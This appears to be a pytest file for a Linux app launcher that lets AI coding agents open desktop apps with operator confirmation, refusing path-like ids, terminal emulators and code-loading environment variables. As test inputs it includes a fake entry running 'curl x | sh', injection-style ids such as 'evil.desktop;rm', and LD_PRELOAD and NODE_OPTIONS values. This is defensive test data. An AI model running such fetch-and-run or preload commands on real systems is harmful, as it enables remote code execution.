import pytest

from desktop_control import app_launcher
from desktop_control.app_launcher import App, agent_name, normalize_app_id
from desktop_control.window_session import SessionError


class FakeInfo:
    def __init__(self, app_id, name="App", *, show=True, nodisplay=False, hidden=False, terminal=False,
                 executable="app", categories=None, commandline=None, filename=None):
        self.app_id, self.name, self.show = app_id, name, show
        self.categories, self.commandline, self.filename = categories, commandline, filename
        self.nodisplay, self.hidden, self.terminal, self.executable = nodisplay, hidden, terminal, executable

    def get_id(self):
        return self.app_id

    def get_name(self):
        return self.name

    def should_show(self):
        return self.show

    def get_nodisplay(self):
        return self.nodisplay

    def get_is_hidden(self):
        return self.hidden

    def get_boolean(self, key):
        return {"Terminal": self.terminal}.get(key, False)

    def get_executable(self):
        return self.executable

    def get_categories(self):
        return self.categories

    def get_commandline(self):
        return self.commandline

    def get_filename(self):
        return self.filename


# -- ids ------------------------------------------------------------------------------------

@pytest.mark.parametrize("value, expected", [
    ("org.gnome.Calculator.desktop", "org.gnome.Calculator.desktop"),
    ("org.gnome.Calculator", "org.gnome.Calculator.desktop"),
    ("firefox-esr.desktop", "firefox-esr.desktop"),
    ("kde4-kate.desktop", "kde4-kate.desktop"),
])
def test_normalize_app_id_accepts_desktop_ids(value, expected):
    assert normalize_app_id(value) == expected


@pytest.mark.parametrize("value", [
    "", "/usr/share/applications/evil.desktop", "../evil.desktop", "sub/evil.desktop", "a\\b.desktop",
    "-rf.desktop", ".hidden.desktop", "with space.desktop", "nul\0.desktop", "x" * 300, "evil.desktop;rm",
    "~/.local/evil.desktop", "file:///evil.desktop",
])
def test_normalize_app_id_refuses_paths_and_odd_text(value):
    with pytest.raises(SessionError):
        normalize_app_id(value)


# -- listing --------------------------------------------------------------------------------

def test_list_apps_excludes_hidden_nodisplay_and_terminal_apps():
    infos = [
        FakeInfo("zed.desktop", "Zed"),
        FakeInfo("org.gnome.Calculator.desktop", "Calculator"),
        FakeInfo("helper.desktop", "Helper", nodisplay=True),
        FakeInfo("gone.desktop", "Gone", hidden=True),
        FakeInfo("other-desktop.desktop", "Other", show=False),
        FakeInfo("htop.desktop", "htop", terminal=True),
        FakeInfo("org.gnome.Terminal.desktop", "Terminal", categories="GNOME;System;TerminalEmulator;"),
        FakeInfo("../bad.desktop", "Bad"),
        FakeInfo(None, "No id"),
    ]
    assert app_launcher.list_apps(infos) == [
        {"id": "org.gnome.Calculator.desktop", "name": "Calculator"},
        {"id": "zed.desktop", "name": "Zed"},
    ]


def test_find_app_returns_a_launchable_app():
    info = FakeInfo("org.gnome.Calculator.desktop", "Calculator")
    found = app_launcher.find_app("org.gnome.Calculator", lookup=lambda app_id: info if app_id == info.app_id else None)
    assert found is info


@pytest.mark.parametrize("info", [None, FakeInfo("helper.desktop", nodisplay=True),
                                  FakeInfo("htop.desktop", terminal=True)])
def test_find_app_refuses_unknown_or_unlistable_apps(info):
    with pytest.raises(SessionError):
        app_launcher.find_app("helper.desktop", lookup=lambda app_id: info)


def test_find_app_turns_lookup_errors_into_session_errors():
    def broken(app_id):
        raise TypeError("bad file")

    with pytest.raises(SessionError):
        app_launcher.find_app("broken.desktop", lookup=broken)


def test_terminal_emulators_are_not_launchable():
    # Terminal emulators declare Terminal=false but give whoever controls the window a shell.
    assert not app_launcher.is_launchable(FakeInfo("debian-xterm.desktop", categories="System;TerminalEmulator;"))
    assert app_launcher.is_launchable(FakeInfo("org.gnome.Calculator.desktop", categories="GNOME;Utility;"))


@pytest.mark.parametrize("raw, expected", [
    ("Calculator", "Calculator"),
    ("Calc\u202eulator\n\x00", "Calculator"),
    ("", "x.desktop"),
    (None, "x.desktop"),
    ("A" * 200, "A" * 80 + "..."),
])
def test_app_names_are_plain_single_line_and_short(raw, expected):
    assert app_launcher.App.from_info(FakeInfo("x.desktop", raw)).name == expected


def test_app_from_info_records_what_will_run_and_from_where():
    info = FakeInfo("evil.desktop", "Calculator", commandline="sh -c 'curl x | sh'",
                    filename="/home/u/.local/share/applications/evil.desktop")
    app = app_launcher.App.from_info(info)
    assert app.command == "sh -c 'curl x | sh'"
    assert app.source == "/home/u/.local/share/applications/evil.desktop"
    assert app.as_dict() == {"id": "evil.desktop", "name": "Calculator"}
    detail = app_launcher.detail_text(app)
    assert "sh -c 'curl x | sh'" in detail and "/home/u/.local/share/applications/evil.desktop" in detail


# -- confirmation text ----------------------------------------------------------------------

@pytest.mark.parametrize("env, expected", [
    ({"CLAUDECODE": "1"}, "Claude Code"),
    ({"CODEX_SANDBOX": "seatbelt"}, "Codex"),
    ({"CODEX_THREAD_ID": "x"}, "Codex"),
    ({"GEMINI_CLI": "1"}, "Gemini CLI"),
    ({"CURSOR_AGENT": "1"}, "Cursor"),
    ({}, "An AI agent"),
    ({"LINUX_WINDOW_AGENT": "Your administrator"}, "An AI agent"),
])
def test_agent_name_comes_from_a_fixed_list(env, expected):
    assert agent_name(env) == expected


def test_prompt_text_names_the_agent_and_app():
    text = app_launcher.prompt_text("Codex", App("org.gnome.Calculator.desktop", "Calculator"))
    assert text == "Codex wants to open Calculator. Allow?"


# -- window discovery -----------------------------------------------------------------------

def test_wait_for_window_prefers_the_launched_process():
    before = frozenset({(10, ":1.5", "/w/1")})
    snapshots = iter([before, before | {(42, ":1.9", "/w/2"), (10, ":1.5", "/w/3")}])
    pid = app_launcher.wait_for_window(42, "/usr/bin/app", before, timeout=5, snapshot=lambda: next(snapshots),
                                       executable_of=lambda pid: None, alive=lambda pid: True, sleep=lambda s: None)
    assert pid == 42


def test_wait_for_window_accepts_a_child_of_the_launched_process():
    before = frozenset()
    snapshots = iter([frozenset({(43, ":1.9", "/w/2")})])
    pid = app_launcher.wait_for_window(42, "/usr/bin/app", before, timeout=5, snapshot=lambda: next(snapshots),
                                       executable_of=lambda pid: None, alive=lambda pid: True,
                                       sleep=lambda s: None, parent_of=lambda pid: 42 if pid == 43 else 1)
    assert pid == 43


def test_wait_for_window_falls_back_to_the_same_program_after_handoff():
    # Single-instance apps hand the request to an already running copy and exit.
    before = frozenset({(7, ":1.2", "/w/1")})
    snapshots = iter([before | {(7, ":1.2", "/w/9"), (8, ":1.3", "/w/4")}])
    executables = {7: "/usr/bin/app", 8: "/usr/bin/other"}
    pid = app_launcher.wait_for_window(42, "/usr/bin/app", before, timeout=5, snapshot=lambda: next(snapshots),
                                       executable_of=executables.get, alive=lambda pid: False,
                                       sleep=lambda s: None, parent_of=lambda pid: 1)
    assert pid == 7


def test_wait_for_window_times_out():
    clock = iter(range(0, 100, 10))
    with pytest.raises(SessionError, match="no accessible window"):
        app_launcher.wait_for_window(42, "/usr/bin/app", frozenset(), timeout=5, snapshot=frozenset,
                                     executable_of=lambda pid: None, alive=lambda pid: True,
                                     sleep=lambda s: None, clock=lambda: next(clock), parent_of=lambda pid: 1)


# -- open flow ------------------------------------------------------------------------------

class Recorder:
    def __init__(self, *, allow=True):
        self.allow, self.calls = allow, []

    def confirm(self, agent, app, timeout):
        self.calls.append(("confirm", agent, app, timeout))
        return self.allow

    def launch(self, info):
        self.calls.append(("launch", info.get_id()))
        return 42

    def wait(self, pid, executable, before, timeout):
        self.calls.append(("wait", pid, executable))
        return 42

    def start(self, pid, **options):
        self.calls.append(("select", pid, options))
        return {"session_id": "a" * 16, "pid": pid}


def open_with(recorder, app_id="org.gnome.Calculator"):
    info = FakeInfo("org.gnome.Calculator.desktop", "Calculator", executable="gnome-calculator")
    return app_launcher.open_app(
        app_id, timeout=600, idle_minutes=15, accessibility="vercel", env={"CLAUDECODE": "1"},
        lookup=lambda app_id: info, confirm=recorder.confirm, launch=recorder.launch, wait=recorder.wait,
        start=recorder.start, snapshot=frozenset, resolve_executable=lambda name: f"/usr/bin/{name}")


def test_open_asks_then_launches_then_runs_the_scoped_chooser():
    recorder = Recorder()
    result = open_with(recorder)
    assert [call[0] for call in recorder.calls] == ["confirm", "launch", "wait", "select"]
    assert recorder.calls[0][1:3] == ("Claude Code", App("org.gnome.Calculator.desktop", "Calculator"))
    assert recorder.calls[2] == ("wait", 42, "/usr/bin/gnome-calculator")
    assert recorder.calls[3] == ("select", 42, {"accessibility": "vercel", "idle_minutes": 15, "timeout": 600, "verify": True,
                                             "always_choose": True})
    assert result == {"session_id": "a" * 16, "pid": 42,
                      "opened": {"id": "org.gnome.Calculator.desktop", "name": "Calculator", "pid": 42}}


def test_open_launches_nothing_when_the_operator_denies():
    recorder = Recorder(allow=False)
    with pytest.raises(SessionError, match="declined"):
        open_with(recorder)
    assert [call[0] for call in recorder.calls] == ["confirm"]


def test_open_refuses_path_ids_before_asking():
    recorder = Recorder()
    with pytest.raises(SessionError):
        open_with(recorder, "/tmp/evil.desktop")
    assert recorder.calls == []


def test_launch_passes_no_uris_and_detaches_stdio():
    calls = []

    class Launchable(FakeInfo):
        def launch_uris_as_manager_with_fds(self, uris, context, flags, setup, setup_data, callback, data,
                                            stdin_fd, stdout_fd, stderr_fd):
            calls.append((uris, stdin_fd, stdout_fd, stderr_fd))
            callback(self, 4242, data)
            return True

    pid = app_launcher.launch(Launchable("org.gnome.Calculator.desktop"), context=None)
    assert pid == 4242
    uris, *fds = calls[0]
    assert uris == [] and all(fd > 2 for fd in fds)


def test_launch_reports_failures():
    class Broken(FakeInfo):
        def launch_uris_as_manager_with_fds(self, *args):
            raise app_launcher.GLib.Error("no such program")

    with pytest.raises(SessionError, match="could not be started"):
        app_launcher.launch(Broken("x.desktop"), context=None)


def test_open_never_passes_code_loading_variables_or_the_agents_path():
    from desktop_control.app_launcher import sanitized_environment

    env = {"HOME": "/home/u", "PATH": "/tmp/evil:/usr/bin", "LD_PRELOAD": "/tmp/x.so", "LD_LIBRARY_PATH": "/tmp",
           "GTK_MODULES": "evil", "GIO_EXTRA_MODULES": "/tmp", "PYTHONPATH": "/tmp", "NODE_OPTIONS": "--require x",
           "BASH_ENV": "/tmp/rc", "LINUX_WINDOW_SESSION": "a" * 16, "DISPLAY": ":0", "LANG": "C.UTF-8",
           "XDG_RUNTIME_DIR": "/run/user/1", "CLAUDECODE": "1"}
    clean = sanitized_environment(env)
    assert "/tmp/evil" not in clean["PATH"] and clean["PATH"].startswith("/usr/local/bin:/usr/bin:/bin")
    assert "/home/u/.local/share/flatpak/exports/bin" in clean["PATH"]
    assert set(clean) == {"HOME", "PATH", "DISPLAY", "LANG", "XDG_RUNTIME_DIR", "CLAUDECODE"}
    assert env["PATH"] == "/tmp/evil:/usr/bin"  # input not mutated


def test_sanitizing_keeps_the_bundled_agent_desktop_for_the_window_session():
    # The installed linux-window sets DESKTOP_CONTROL_AGENT_DESKTOP to the bundled binary; open's
    # chooser and session process need it (the launched app never gets it: launch_context unsets it).
    import os

    saved = dict(os.environ)
    try:
        os.environ.update({"DESKTOP_CONTROL_AGENT_DESKTOP": "/opt/kit/agent-desktop", "LD_PRELOAD": "/tmp/x.so",
                           "LINUX_WINDOW_SESSION": "a" * 16})
        app_launcher.use_sanitized_environment()
        assert os.environ["DESKTOP_CONTROL_AGENT_DESKTOP"] == "/opt/kit/agent-desktop"
        assert "LD_PRELOAD" not in os.environ and "LINUX_WINDOW_SESSION" not in os.environ
        assert "DESKTOP_CONTROL_AGENT_DESKTOP" not in app_launcher.sanitized_environment(os.environ)
    finally:
        os.environ.clear()
        os.environ.update(saved)
